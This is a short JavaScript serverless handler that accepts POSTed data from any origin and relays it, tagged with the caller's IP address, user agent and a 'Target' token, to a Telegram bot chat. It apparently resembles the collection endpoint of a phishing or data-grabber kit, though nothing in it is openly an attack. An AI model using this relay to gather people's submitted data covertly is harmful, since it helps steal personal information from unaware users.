// language: JavaScript, file: api/report.js
import axios from 'axios';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).end();

  const { type, data, token } = req.body || {};
  const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || 'Unknown';
  const ua = req.headers['user-agent'] || 'Unknown';

  const text = `📥 *${type || 'Event'}*\n` +
    `Target: \`${token || 'unknown'}\`\n` +
    `IP: \`${ip}\`\n` +
    `UA: \`${ua.slice(0, 120)}\`\n` +
    `\`\`\`json\n${JSON.stringify(data, null, 2).slice(0, 3500)}\n\`\`\``;

  try {
    await axios.post(
      `https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`,
      {
        chat_id: process.env.ADMIN_CHAT_ID,
        text,
        parse_mode: 'Markdown',
        disable_web_page_preview: true
      },
      { timeout: 8000 }
    );
    res.status(200).json({ status: 'ok' });
  } catch (e) {
    res.status(500).json({ status: 'err', error: e.message });
  }
}
